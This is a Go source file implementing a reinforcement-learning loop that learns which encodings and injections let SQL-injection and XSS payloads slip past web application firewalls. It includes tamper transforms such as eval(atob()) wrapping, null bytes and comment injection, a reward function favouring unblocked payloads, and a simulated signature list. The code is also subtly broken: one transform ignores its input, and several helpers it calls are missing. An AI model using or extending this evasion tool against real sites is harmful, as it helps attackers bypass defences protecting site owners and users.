package ml

import (
	"fmt"
	"math"
	"math/rand"
	"strings"
	"sync"
	"time"
)

type RLFeedbackLoop struct {
	Mu             sync.Mutex
	Episode        int
	SuccessRate    float64
	TotalAttempts  int
	TotalSuccesses int
	RewardHistory  []float64
	Epsilon        float64
	Gamma          float64
	LearningRate   float64
	QTable         map[string]float64
	StateHistory   []string
	ActionHistory  []string
	RewardSum      float64
	BestPayload    string
	BestScore      float64
}

type RLState struct {
	WAFType       int
	LastBlocked   bool
	Consecutive   int
	PayloadLength int
	EncodeDepth   int
}

type RLAPayload struct {
	Original  string
	Transform string
	Score     float64
	Blocked   bool
}

func NewRLFeedbackLoop() *RLFeedbackLoop {
	return &RLFeedbackLoop{
		Epsilon:      0.3,
		Gamma:        0.9,
		LearningRate: 0.1,
		QTable:       make(map[string]float64),
		BestScore:    -1.0,
	}
}

var rlTransforms = []string{
	"url_encode",
	"double_encode",
	"unicode_encode",
	"hex_encode",
	"base64_wrap",
	"comment_inject",
	"case_variation",
	"tab_inject",
	"newline_inject",
	"null_byte",
	"param_pollution",
	"chunked_encode",
	"buffer_overflow",
	"mixed_case",
	"space2comment",
	"equaltolike",
	"between",
}

func (rl *RLFeedbackLoop) stateKey(s RLState) string {
	return fmt.Sprintf("%d_%t_%d_%d_%d", s.WAFType, s.LastBlocked, s.Consecutive%5, s.PayloadLength/20, s.EncodeDepth)
}

func (rl *RLFeedbackLoop) ChooseAction(state RLState) string {
	key := rl.stateKey(state)

	rl.Mu.Lock()
	qVal, exists := rl.QTable[key]
	epsilon := rl.Epsilon
	rl.Mu.Unlock()

	if !exists || rand.Float64() < epsilon {
		return rlTransforms[rand.Intn(len(rlTransforms))]
	}

	_ = qVal
	bestAction := rlTransforms[0]
	bestQ := -1e9

	rl.Mu.Lock()
	for _, a := range rlTransforms {
		ak := key + "_" + a
		if v, ok := rl.QTable[ak]; ok && v > bestQ {
			bestQ = v
			bestAction = a
		}
	}
	rl.Mu.Unlock()

	if bestQ < 0 {
		return rlTransforms[rand.Intn(len(rlTransforms))]
	}

	return bestAction
}

func (rl *RLFeedbackLoop) ApplyTransform(payload string, action string) string {
	switch action {
	case "url_encode":
		return urlEncodeBypass(rlApplyTransform)
	case "double_encode":
		return doubleURLEncode(payload)
	case "unicode_encode":
		return unicodeBypass(payload)
	case "hex_encode":
		return hexEncodeBypass(payload)
	case "base64_wrap":
		return base64Wrap(payload)
	case "comment_inject":
		return commentInjectionBypass(payload)
	case "case_variation":
		return caseVariationBypass(payload)
	case "tab_inject":
		return tabInjectionBypass(payload)
	case "newline_inject":
		return newlineBypass(payload)
	case "null_byte":
		return nullByteBypass(payload)
	case "param_pollution":
		return paramPollutionBypass(payload)
	case "chunked_encode":
		return chunkedBypass(payload)
	case "buffer_overflow":
		return bufferOverflowBypass(payload)
	case "mixed_case":
		return mixedCaseBypass(payload)
	case "space2comment":
		return strings.ReplaceAll(payload, " ", "/**/")
	case "equaltolike":
		return strings.ReplaceAll(payload, "=", " LIKE ")
	case "between":
		return strings.ReplaceAll(payload, ">", " NOT BETWEEN 0 AND ")
	default:
		return payload
	}
}

var rlApplyTransform string

func doubleURLEncode(p string) string {
	first := urlEncodeString(p)
	return urlEncodeString(first)
}

func urlEncodeString(s string) string {
	var r []string
	for _, c := range s {
		r = append(r, fmt.Sprintf("%%%02X", c))
	}
	return strings.Join(r, "")
}

func base64Wrap(p string) string {
	b64 := make([]byte, (len(p)+2)/3*4)
	n := 0
	for i := 0; i < len(p); i += 3 {
		var val int
		val = int(p[i]) << 16
		if i+1 < len(p) {
			val |= int(p[i+1]) << 8
		}
		if i+2 < len(p) {
			val |= int(p[i+2])
		}
		const chars = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
		b64[n] = chars[(val>>18)&0x3F]
		b64[n+1] = chars[(val>>12)&0x3F]
		if i+1 < len(p) {
			b64[n+2] = chars[(val>>6)&0x3F]
		} else {
			b64[n+2] = '='
		}
		if i+2 < len(p) {
			b64[n+3] = chars[val&0x3F]
		} else {
			b64[n+3] = '='
		}
		n += 4
	}
	return fmt.Sprintf("eval(atob('%s'))", string(b64))
}

func mixedCaseBypass(p string) string {
	var r strings.Builder
	for _, c := range p {
		if c >= 'a' && c <= 'z' && rand.Intn(2) == 0 {
			r.WriteRune(c - 32)
		} else if c >= 'A' && c <= 'Z' && rand.Intn(2) == 0 {
			r.WriteRune(c + 32)
		} else {
			r.WriteRune(c)
		}
	}
	return r.String()
}

func (rl *RLFeedbackLoop) ComputeReward(payload string, blocked bool, elapsed time.Duration) float64 {
	reward := 0.0

	if !blocked {
		reward += 10.0
		if len(payload) < 100 {
			reward += 2.0
		}
		if strings.Contains(payload, "'") || strings.Contains(payload, "<") {
			reward += 3.0
		}
	} else {
		reward -= 5.0
		if elapsed < 100*time.Millisecond {
			reward -= 2.0
		}
	}

	complexity := 0
	if strings.Contains(payload, "%") {
		complexity++
	}
	if strings.Contains(payload, "/**/") {
		complexity++
	}
	if strings.Contains(payload, "LIKE") {
		complexity++
	}
	reward += float64(complexity) * 0.5

	return reward
}

func (rl *RLFeedbackLoop) Update(state RLState, action string, reward float64, nextState RLState) {
	key := rl.stateKey(state)
	nextKey := rl.stateKey(nextState)
	actionKey := key + "_" + action

	rl.Mu.Lock()
	defer rl.Mu.Unlock()

	currentQ := rl.QTable[actionKey]
	nextMaxQ := 0.0

	for _, a := range rlTransforms {
		nk := nextKey + "_" + a
		if v, ok := rl.QTable[nk]; ok && v > nextMaxQ {
			nextMaxQ = v
		}
	}

	newQ := currentQ + rl.LearningRate*(reward+rl.Gamma*nextMaxQ-currentQ)
	rl.QTable[actionKey] = newQ
	rl.QTable[key] = newQ

	rl.RewardSum += reward
	rl.TotalAttempts++

	if reward > 0 {
		rl.TotalSuccesses++
	}

	if rl.TotalAttempts > 0 {
		rl.SuccessRate = float64(rl.TotalSuccesses) / float64(rl.TotalAttempts)
	}

	if rl.Epsilon > 0.01 {
		rl.Epsilon *= 0.999
	}
}

func (rl *RLFeedbackLoop) TrainEpisode(payload string, wafType int, simulateBlock func(string) bool) RLAPayload {
	state := RLState{
		WAFType:       wafType,
		LastBlocked:   true,
		PayloadLength: len(payload),
	}

	action := rl.ChooseAction(state)
	transformed := rl.ApplyTransform(payload, action)

	start := time.Now()
	blocked := simulateBlock(transformed)
	elapsed := time.Since(start)

	reward := rl.ComputeReward(transformed, blocked, elapsed)

	nextState := RLState{
		WAFType:       wafType,
		LastBlocked:   blocked,
		Consecutive:   state.Consecutive + 1,
		PayloadLength: len(transformed),
	}

	rl.Update(state, action, reward, nextState)

	rl.Mu.Lock()
	rl.Episode++
	rl.StateHistory = append(rl.StateHistory, fmt.Sprintf("%d", wafType))
	rl.ActionHistory = append(rl.ActionHistory, action)

	if !blocked && reward > rl.BestScore {
		rl.BestScore = reward
		rl.BestPayload = transformed
	}
	rl.Mu.Unlock()

	return RLAPayload{
		Original:  payload,
		Transform: transformed,
		Score:     reward,
		Blocked:   blocked,
	}
}

func (rl *RLFeedbackLoop) RunTrainingCycle(payloads []string, wafType int, epoch int, simulateBlock func(string) bool) []RLAPayload {
	rl.Mu.Lock()
	rl.Episode = 0
	rl.RewardHistory = make([]float64, 0)
	rl.Mu.Unlock()

	var results []RLAPayload
	for e := 0; e < epoch; e++ {
		for _, p := range payloads {
			result := rl.TrainEpisode(p, wafType, simulateBlock)
			results = append(results, result)

			rl.Mu.Lock()
			rl.RewardHistory = append(rl.RewardHistory, result.Score)
			rl.Mu.Unlock()
		}
	}

	return results
}

func (rl *RLFeedbackLoop) GenerateOptimalBypass(originalPayload string, wafType int, simulateBlock func(string) bool) string {
	bestPayload := originalPayload
	bestReward := -1e9

	for i := 0; i < 100; i++ {
		result := rl.TrainEpisode(originalPayload, wafType, simulateBlock)
		if !result.Blocked && result.Score > bestReward {
			bestReward = result.Score
			bestPayload = result.Transform
		}

		rl.Mu.Lock()
		sr := rl.SuccessRate
		rl.Mu.Unlock()

		if sr > 0.8 && i > 10 {
			break
		}
	}

	return bestPayload
}

func SimulateWAFBlock(payload string, wafType int) bool {
	indicators := map[int][]string{
		0: {},
		1: {"'", "<script", "alert(", "onerror=", "onload="},
		2: {"'", "<script", "../", "exec ", "union", "sleep"},
		3: {"'", "<script", "${", "{{", "../"},
		4: {"'", "<script", "../", "onerror=", "onfocus="},
	}

	sigs, ok := indicators[wafType]
	if !ok {
		sigs = indicators[1]
	}

	payloadLower := strings.ToLower(payload)
	for _, sig := range sigs {
		if strings.Contains(payloadLower, strings.ToLower(sig)) {
			if rand.Float64() < 0.7 {
				return true
			}
		}
	}

	encodedCount := strings.Count(payload, "%")
	if encodedCount > 10 {
		return false
	}

	return false
}

func (rl *RLFeedbackLoop) GetStats() map[string]interface{} {
	rl.Mu.Lock()
	defer rl.Mu.Unlock()

	return map[string]interface{}{
		"episode":        rl.Episode,
		"success_rate":   math.Round(rl.SuccessRate*100) / 100,
		"total_attempts": rl.TotalAttempts,
		"total_success":  rl.TotalSuccesses,
		"epsilon":        math.Round(rl.Epsilon*100) / 100,
		"qtable_size":    len(rl.QTable),
		"best_score":     math.Round(rl.BestScore*100) / 100,
		"best_payload":   rl.BestPayload,
	}
}
